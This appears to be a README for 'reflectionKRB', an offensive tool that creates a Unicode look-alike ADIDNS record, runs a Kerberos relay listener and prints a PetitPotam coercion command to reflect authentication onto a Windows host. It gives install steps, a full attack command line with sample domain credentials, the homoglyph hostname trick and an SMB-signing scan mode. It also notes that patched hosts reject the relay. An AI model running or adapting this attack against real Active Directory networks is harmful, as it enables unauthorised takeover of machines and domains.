# reflectionKRB

It creates the Unicode DNS record, starts an in-process kerberos relay listener, then prints the petitpotam command to run from another shell

This project reuses selected code from `krbrelayx` for the relay server and ADIDNS record handling - Upstream project: https://github.com/dirkjanm/krbrelayx

Reference : https://www.synacktiv.com/publications/bypassing-windows-authentication-reflection-mitigations-for-system-shells-part

## Install

```bash
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt
```

## Usage

```bash
python3 reflectionKRB.py 'domain.local/user:Password123!' -target client01.domain.local -dc-ip 192.168.56.10 -listener-ip 192.168.56.99 -add
```

The tool converts the target hostname to a unicode DNS record :

```text
CLIENT01 -> CⓁIENT01
client01.domain.local -> CⓁIENT01․domain․local
```

Use `-add` to create a new DNS node or `-modify` to update an existing one

Then run the printed petitpotam command in another shell - If petitpotam fails right after DNS creation, wait a few seconds for ADIDNS/DNS cache propagation and retry

![reflectionKRB usage](images/usage.png)

![reflectionKRB relay success](images/relay-success.png)

## Scan

```bash
python3 reflectionKRB.py 'domain.local/user:Password123!' -dc-ip 192.168.56.10 -scan hosts.txt
```

This reads one host or IP per line and reports whether SMB signing is required

![reflectionKRB scan](images/scan.png)

On patched Windows hosts, SMB reflection may still receive the Kerberos `AP-REQ` but fail during SMB session setup with `STATUS_ACCESS_DENIED` - I suggest [to check out synacktiv's posts](https://www.synacktiv.com/publications/bypassing-windows-authentication-reflection-mitigations-for-system-shells-part
) - No way to bypass the new patch is known to date (if there is one, i'm not aware of it)

## Patched Host Behavior

![reflectionKRB patched host setup](images/patched-denied-setup.png)

The typical failure is `STATUS_ACCESS_DENIED` during SMB session setup

![reflectionKRB patched host access denied](images/patched-denied-status.png)
